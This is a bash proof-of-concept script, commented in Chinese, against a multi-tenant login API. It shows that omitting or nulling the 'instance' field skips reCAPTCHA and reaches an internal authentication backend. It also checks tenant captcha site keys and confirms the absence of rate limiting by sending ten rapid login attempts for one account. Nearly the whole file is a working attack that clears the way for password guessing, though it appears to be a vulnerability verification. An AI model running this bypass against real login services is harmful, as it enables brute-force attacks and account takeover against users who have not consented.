#!/usr/bin/env bash
# bcpamat 系多租户登录面：省略 instance 字段即跳过 reCAPTCHA，直达内网 SGI 认证后端
# 用法：HOST=bcpamat.example.com ./bcpamat_recaptcha_instance_omit.sh [usuario] [senha]
set -u
HOST="${HOST:?set HOST}"
U="${1:-A123456}"
P="${2:-123456}"
CURL=(curl -sk --noproxy '*' --max-time 20 -H 'Content-Type: application/json')

echo "== [1] 负控：带 instance（演练验证码确被触发） =="
"${CURL[@]}" -d "{\"usuario\":\"$U\",\"senha\":\"$P\",\"instance\":\"bcpamat\",\"tokenRecaptcha\":\"\"}" \
  -w '\n--> HTTP %{http_code} size=%{size_download}\n' "https://$HOST/auth/autentica/login"

echo "== [2] 负控变体：instance 空串（应为 400 验证码错误） =="
"${CURL[@]}" -d "{\"usuario\":\"$U\",\"senha\":\"$P\",\"instance\":\"\",\"tokenRecaptcha\":\"\"}" \
  -w '\n--> HTTP %{http_code} size=%{size_download}\n' "https://$HOST/auth/autentica/login"

echo "== [3] 正控：省略 instance（应 200 + mensagemSGI） =="
"${CURL[@]}" -d "{\"usuario\":\"$U\",\"senha\":\"$P\",\"tokenRecaptcha\":\"\"}" \
  -w '\n--> HTTP %{http_code} size=%{size_download}\n' "https://$HOST/auth/autentica/login"

echo "== [4] 正控变体：instance=null =="
"${CURL[@]}" -d "{\"usuario\":\"$U\",\"senha\":\"$P\",\"instance\":null,\"tokenRecaptcha\":\"\"}" \
  -w '\n--> HTTP %{http_code} size=%{size_download}\n' "https://$HOST/auth/autentica/login"

echo "== [5] 用户名格式校验确认（应 400 Credenciais Inválidas） =="
"${CURL[@]}" -d '{"usuario":"zzworker.naoexiste","senha":"123456","tokenRecaptcha":""}' \
  -w '\n--> HTTP %{http_code} size=%{size_download}\n' "https://$HOST/auth/autentica/login"

echo "== [6] 租户验证码配置侧证 =="
for inst in appProposta bcpamat; do
  curl -sk --noproxy '*' -w "  <== $inst HTTP %{http_code} size=%{size_download}\n" \
    "https://$HOST/auth/recaptcha/siteKey/$inst"
done

echo "== [7] 无频控确认：同一账号连发 10 次（1.5s 间隔） =="
for i in $(seq 1 10); do
  "${CURL[@]}" -o /dev/null \
    -d "{\"usuario\":\"$U\",\"senha\":\"$P\",\"tokenRecaptcha\":\"\"}" \
    -w "  #$i HTTP %{http_code} size=%{size_download}\n" "https://$HOST/auth/autentica/login"
  sleep 1.5
done